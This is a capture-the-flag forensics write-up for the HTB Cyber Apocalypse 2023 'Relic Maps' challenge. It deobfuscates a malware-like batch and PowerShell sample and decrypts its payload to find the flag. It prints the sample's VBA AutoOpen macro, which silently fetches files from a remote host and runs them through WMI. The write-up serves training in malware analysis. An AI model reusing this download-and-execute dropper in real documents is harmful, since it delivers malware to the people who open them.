---
title: HTB Cyber Apocalypse 2023 - (Forensics) Relic Maps
date: '2023-03-23T15:00:05+03:00'
tags:
  - HTB_Cyber_Apocalypse_2023
  - CTF
  - forensics
oldSlug: HTB-Cyber-Apocalypse-2023-Relic-Maps
summary: >-
  Writeup for the Relic Maps (Forensics, Medium) from HTB Cyber Apocalypse 2023.
  This challenge involved deobfuscating some batch scripting and some
  powershell.
---


'Relic Maps' was one of the challenges in the 'Forensics' category at HTB's Cyber Apocalypse 2023. Its difficulty was "Medium".  
The challenge had a malware-like sample that had obfuscated batch script (.bat) code.

### Challenge description

We got a docker container running a web app and a reference to 'http://relicmaps.htb:/relicmaps.one'.  
relicmaps.htb can be replaced with the IP address of the container.  

### Entry point

We download the relicmaps.one and look at it by using 'strings'.
The only large string in there 

<img src="/assets/img/HTB_Cyber_Apocalypse_2023/relic_maps/strings.png" alt="Using strings" class="center-image" />

There we see some VBA code that downloads another two files (topsecret-maps.one and window.bat)

```text

Function WmiExec(cmdLine )
    Dim objConfig
    Dim objProcess
    Set objWMIService = GetObject("winmgmts:\\.\root\cimv2")
    Set objStartup = objWMIService.Get("Win32_ProcessStartup")
    Set objConfig = objStartup.SpawnInstance_
    objConfig.ShowWindow = 0
    Set objProcess = GetObject("winmgmts:\\.\root\cimv2:Win32_Process")
    WmiExec = dukpatek(objProcess, objConfig, cmdLine)
End Function
Private Function dukpatek(myObjP , myObjC , myCmdL )
    Dim procId
    dukpatek = myObjP.Create(myCmdL, Null, myObjC, procId)
End Function
Sub AutoOpen()
    ExecuteCmdAsync "cmd /c powershell Invoke-WebRequest -Uri http://relicmaps.htb/uploads/soft/topsecret-maps.one -OutFile $env:tmp\tsmap.one; Start-Process -Filepath $env:tmp\tsmap.one"
            ExecuteCmdAsync "cmd /c powershell Invoke-WebRequest -Uri http://relicmaps.htb/get/DdAbds/window.bat -OutFile $env:tmp\system32.bat; Start-Process -Filepath $env:tmp\system32.bat"
' Exec process using WScript.Shell (asynchronous)
Sub WscriptExec(cmdLine )
    CreateObject("WScript.Shell").Run cmdLine, 0
Sub ExecuteCmdAsync(targetPath )
    On Error Resume Next
    Err.Clear
    wimResult = WmiExec(targetPath)
    If Err.Number <> 0 Or wimResult <> 0 Then
        Err.Clear
        WscriptExec targetPath
    End If
    On Error Goto 0
window.resizeTo 0,0
```

topsecret-maps.one is not very interesting.  
However, window.bat seems to have some obfuscated code

The main things from window.bat are:
- A lot of substitutions being defined
- At the end of the file, the obfuscated code
- Somewhere in the middle, there's a comment containing a very long line (this will be relevant later)

### Deobfuscating the code

First, let's use those substitutions and deobfuscate the code.  
For this, I wrote a simple powershell script:

```python

def main():
        f = open('substitution.txt', 'r')
        substitutions = {}

        for line in f:
                line = line.strip()
                line = line[1:-1]

                fragments = line.split('=',1)
                substitutions[fragments[0]] = fragments[1]
        f.close()

        f = open('target_string.txt', 'r')

        for line in f:
                line = line.strip()
                for key in substitutions:
                        line = line.replace(key, substitutions[key])
                line = line.replace('%%', '')
                print(line)

        f.close()


if __name__=='__main__':
        main()
```

In substitutions.txt, I have a list of strings that look like this:
```bash

"ualBOGvshk=ws"
"PxzdwcSExs= /"
"ndjtYQuanY=po"
```

Those are taken right from the window.bat file.

<img src="/assets/img/HTB_Cyber_Apocalypse_2023/relic_maps/deobfuscating_bat.png" alt="Deobfuscating bat code" class="center-image" />

After running that script, we can see that the payload is a powershell one-liner (a long one).

### Decrypting the payload

The powershell payload will look for that long comment in the middle of the .bat file, and then it will decrypt it using AES.  
We can obtain the IV and Key for AES by looking at that powershell line:
- IV = 2hn/J717js1MwdbbqMn7Lw==
- Key = 0xdfc6tTBkD+M0zxU7egGVErAsa/NtkVIHXeHDUiW20=

And we can use CyberChef to decrypt the next stage of this 'malware'
<img src="/assets/img/HTB_Cyber_Apocalypse_2023/relic_maps/decrypting.png" alt="Decrypting the payload" class="center-image" />

### Finding the flag

I used the 'magic' module from CyberChef

<img src="/assets/img/HTB_Cyber_Apocalypse_2023/relic_maps/magic.png" alt="Using 'magic'" class="center-image" />

It seems like the payload is a zipped file, so we'll use the 'Gunzip' module on the decrypted output.

<img src="/assets/img/HTB_Cyber_Apocalypse_2023/relic_maps/gunzip.png" alt="Unzipping" class="center-image" />

After using gunzip, we get a valid Windows binary (the MZ-PE characters can be easily seen)

<img src="/assets/img/HTB_Cyber_Apocalypse_2023/relic_maps/looking_for_strings.png" alt="Looking for strings" class="center-image" />

I looked through the output and noticed some strings that might lead to the flag.  
Since they're unicode, I used the 'Remove null bytes' operation to make them more readable.

<img src="/assets/img/HTB_Cyber_Apocalypse_2023/relic_maps/relicmaps_flag.png" alt="Finding the flag" class="center-image" />

And among those strings, I found the flag for this challenge.
